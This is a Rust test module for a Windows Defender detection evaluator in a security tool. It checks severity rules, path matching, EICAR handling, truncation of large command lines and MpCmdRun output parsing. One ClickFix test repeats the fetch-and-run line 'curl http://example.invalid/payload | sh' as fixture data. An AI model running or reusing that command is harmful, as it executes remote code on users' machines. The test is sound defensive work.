    fn a_quarantined_amsi_script_is_a_low_note_grouped_with_its_file() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let script = r"C:\Users\a\AppData\Local\Temp\mk2.ps1";
        let amsi = ThreatDetection { resources: vec![format!("amsi:_{script}")], ..det(2, 3, now) };
        let file = ThreatDetection {
            resources: vec![r"file:_\Device\HarddiskVolume3\Users\a\AppData\Local\Temp\MK2.ps1".into()],
            ..det(2, 1, now)
        };
        let threats = [
            threat("Trojan:PowerShell/Fleisnam.D", 5, false, true, amsi.clone()),
            threat("Trojan:PowerShell/Fleisnam.E", 4, true, false, file),
        ];
        let f = evaluate_with(&meta, &threats, now, &|_| true);
        assert_eq!(f.len(), 1, "one script, one finding: {f:#?}");
        assert_eq!((f[0].status, f[0].severity), (Status::Warn, Severity::Low));
        assert_eq!(f[0].evidence["threat"], "Trojan:PowerShell/Fleisnam.D");
        assert_eq!(f[0].evidence["also_detected"], "Trojan:PowerShell/Fleisnam.E");
        assert_eq!(f[0].evidence["amsi_blocked"], "true");
        assert!(f[0].summary.starts_with("Defender quarantined Trojan:PowerShell/Fleisnam.D in"), "{}", f[0].summary);

        // Blocked by AMSI more than a week ago: expired like any blocked threat.
        let old = ThreatDetection { detected_at: Some(now - khandaq_time::Duration::days(10)), ..amsi };
        assert_eq!(evaluate(&meta, &[threat("Trojan:PowerShell/Fleisnam.D", 5, false, true, old)], now)[0].status, Status::Pass);
        // A failed quarantine of an AMSI detection stays serious.
        let failed = ThreatDetection { resources: vec![format!("amsi:_{script}")], ..det(2, 102, now) };
        let f = evaluate(&meta, &[threat("Trojan:PowerShell/Fleisnam.D", 5, false, true, failed)], now);
        assert_eq!((f[0].status, f[0].severity), (Status::Fail, Severity::Critical));
    }

    /// Launch audit S1: a handled threat that really ran no longer stays Critical for the whole 30 days.
    #[test]
    fn a_handled_threat_that_ran_decays_after_a_week() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let fresh = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, false, true, det(3, 3, now))], now);
        assert_eq!((fresh[0].status, fresh[0].severity), (Status::Warn, Severity::Critical));
        let old = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, false, true, det(10, 3, now))], now);
        assert_eq!((old[0].status, old[0].severity), (Status::Warn, Severity::Medium));
        let still_active = evaluate(&meta, &[threat("Trojan:Win32/Wacatac", 5, true, true, det(10, 3, now))], now);
        assert_eq!((still_active[0].status, still_active[0].severity), (Status::Fail, Severity::Critical));
    }

    #[test]
    fn resource_keys_match_one_path_however_it_is_written() {
        let k = |r: &str| resource_key(r);
        assert_eq!(k(r"amsi:_C:\Temp\X.ps1"), k(r"file:_\Device\HarddiskVolume3\temp\x.ps1"));
        assert_eq!(k(r"file:_C:\a.zip->b.exe"), k(r"file:_D:\a.zip"));
        assert_eq!(k("amsi:_powershell.exe"), None, "a bare host name is not a path");
        assert_eq!(k("CmdLine:_bash -c x"), None);
    }

    #[test]
    fn a_missing_file_is_low_only_if_the_threat_never_ran() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let f = evaluate_with(&meta, &[threat("Trojan:Win32/Wacatac", 5, true, true, det(1, 1, now))], now, &|_| true);
        assert_eq!((f[0].status, f[0].severity), (Status::Warn, Severity::High));
        assert_eq!(f[0].evidence[khandaq_core::resources::FILE_GONE], "true");
        assert_eq!(f[0].evidence["did_execute"], "true");
        assert!(f[0].summary.contains("file is gone") && f[0].summary.contains("it ran"), "{}", f[0].summary);
        let never_ran = evaluate_with(&meta, &[threat("Trojan:Win32/Wacatac", 5, true, false, det(1, 1, now))], now, &|_| true);
        assert_eq!((never_ran[0].status, never_ran[0].severity), (Status::Warn, Severity::Low));
        assert_eq!(never_ran[0].evidence[khandaq_core::resources::FILE_GONE], "true");
        assert_eq!(never_ran[0].evidence["did_execute"], "false");
        assert!(!never_ran[0].summary.contains("it ran"), "{}", never_ran[0].summary);
        let present = evaluate_with(&meta, &[threat("Trojan:Win32/Wacatac", 5, true, true, det(1, 1, now))], now, &|_| false);
        assert_eq!((present[0].status, present[0].severity), (Status::Fail, Severity::Critical));
        assert!(!present[0].evidence.contains_key("file_gone"));
    }

    #[test]
    fn amsi_command_line_and_unknown_resources_are_never_downgraded() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        for resource in ["amsi:_powershell.exe", "CmdLine:_bash -c x", "newkind:_x"] {
            for resources in [vec![resource.to_string()], vec![r"file:_C:\gone.exe".to_string(), resource.to_string()]] {
                let d = ThreatDetection { resources, ..det(1, 1, now) };
                let f = evaluate_with(&meta, &[threat("Trojan:Script/X", 5, true, false, d)], now, &|_| true);
                assert_eq!((f[0].status, f[0].severity), (Status::Fail, Severity::Critical), "{resource}");
                assert!(!f[0].evidence.contains_key("file_gone"));
            }
        }
    }

    /// Removed or quarantined means the file is meant to be gone: those keep their own wording and rules.
    #[test]
    fn a_handled_threat_is_not_a_file_gone_record() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let f = evaluate_with(&meta, &[threat("Trojan:Win32/Wacatac", 4, false, true, det(1, 3, now))], now, &|_| true);
        assert_eq!((f[0].status, f[0].severity), (Status::Warn, Severity::High));
        assert!(!f[0].evidence.contains_key("file_gone"));
    }

    #[test]
    fn eicar_is_reported_as_the_test_file_it_is() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let f = evaluate(&meta, &[threat("Virus:DOS/EICAR_Test_File", 5, false, false, det(1, 4, now))], now);
        assert_eq!((f[0].status, f[0].severity), (Status::Warn, Severity::Info));
        assert!(f[0].summary.ends_with("harmless anti-virus test file"), "{}", f[0].summary);
        assert_eq!(f[0].evidence["test_file"], "true");
        let s = khandaq_core::score::compute(&f);
        assert_eq!((s.value, s.verdict), (100, khandaq_core::score::Verdict::Safe));
        assert!(!is_test_file("Trojan:Win32/Wacatac"));
    }

    /// A ClickFix detection carries the whole pasted shell script as its resource.
    #[test]
    fn a_huge_command_line_resource_stays_short() {
        let now = UtcTimestamp::now();
        let meta = DefenderDetections::new().meta;
        let script = format!("bash -c \"cat <<'EOF' > /tmp/x\n{}\nEOF\"", "curl http://example.invalid/payload | sh\n".repeat(900));
        assert!(script.len() > 25_000);
        let mut d = det(1, 3, now);
        d.resources = vec![format!("CmdLine:_{script}"), r"file:_C:\Users\a\x.sh".into()];
        let removed = ThreatDetection { status_id: 4, ..d.clone() };
        for t in [threat("Trojan:Win32/ClickFix.STB", 5, true, true, d), threat("Trojan:Win32/ClickFix.STB", 5, false, false, removed)] {
            let f = evaluate(&meta, &[t], now);
            assert!(f[0].summary.contains("ClickFix.STB") && f[0].summary.contains("bash command line"), "{}", f[0].summary);
            assert!(f[0].summary.len() < 300, "{}", f[0].summary.len());
            assert!(f[0].evidence.values().all(|v| v.len() <= crate::MAX_EVIDENCE + 64));
            assert!(f[0].evidence["resources"].contains("truncated"));
            assert!(serde_json::to_string(&f[0]).unwrap().len() < 8_000);
        }
        assert_eq!(describe_resource(r"file:_C:\Users\a\x.exe"), r"C:\Users\a\x.exe");
        assert_eq!(describe_resource("CmdLine:_/usr/bin/zsh -c 'x'"), "zsh command line");
        assert_eq!(describe_resource(r#"cmdline:_"C:\Program Files\PowerShell\pwsh.exe" -c x"#), "pwsh.exe command line");
        assert!(describe_resource(&"a".repeat(5000)).len() < 300);
    }

    #[test]
    fn custom_scan_needs_an_existing_path() {
        let path_scan = DefenderScan::of(ScanKind::Path);
        assert!(path_scan.mp_args(&BTreeMap::new()).is_err(), "a custom scan needs a path");
        let here = std::env::current_dir().unwrap().display().to_string();
        assert_eq!(
            path_scan.mp_args(&[("path".to_string(), here.clone())].into()).unwrap(),
            ["-Scan", "-ScanType", "3", "-File", here.as_str()]
        );
        assert!(path_scan.mp_args(&[("path".to_string(), "relative".to_string())].into()).is_err());
    }

    #[test]
    fn mpcmdrun_location() {
        let v = mpcmdrun_in(Some(r"C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25010.11-0\"), Some(r"C:\Program Files"));
        assert_eq!(v.len(), 2);
        assert!(v[0].to_string_lossy().ends_with("MpCmdRun.exe"));
        assert!(v[0].to_string_lossy().starts_with(r"C:\ProgramData\Microsoft\Windows Defender\Platform"));
        assert_eq!(mpcmdrun_in(Some("  "), None).len(), 0);
    }

    /// Exit code 2 is also a scan error: only a named threat may raise a detection.
    #[test]
    fn exit_code_2_needs_a_named_threat() {
        let found = "Scanning C:\\t\\e.com found 1 threats.\r\nThreat                  : Virus:DOS/EICAR_Test_File\r\n    file                : C:\\t\\e.com\r\n";
        assert_eq!(verdict(2, found), Some(true));
        assert_eq!(verdict(2, "Bedrohung : Trojan:Win32/Wacatac.B!ml"), Some(true));
        let gone = "Scan starting...\r\nCmdTool: Failed with hr = 0x80508023. Check C:\\Temp\\MpCmdRun.log for more information\r\n";
        for out in [gone, "", "Scanning C:/t/e.com", "see https://example.com/a", "at 10:30/12"] {
            assert_eq!(verdict(2, out), None, "{out}");
        }
        assert_eq!(verdict(0, "found no threats"), Some(false));
        assert_eq!(verdict(1, found), None);
    }

    #[cfg(unix)]
    #[test]
    fn runner_returns_code_and_output_and_never_blocks_on_a_full_pipe() {
        let sh = |script: &str| {
            let args = ["-c".to_string(), script.to_string()];
            run_mpcmdrun(std::path::Path::new("/bin/sh"), &args, Duration::from_secs(20), &|| false).unwrap()
        };
        assert_eq!(sh("printf 'V\\000i\\000'; exit 2"), Some((2, "Vi".into())));
        let (code, out) = sh("head -c 3000000 /dev/zero | tr '\\0' x").unwrap();
        assert_eq!((code, out.len() as u64), (0, MAX_OUTPUT));
    }
}
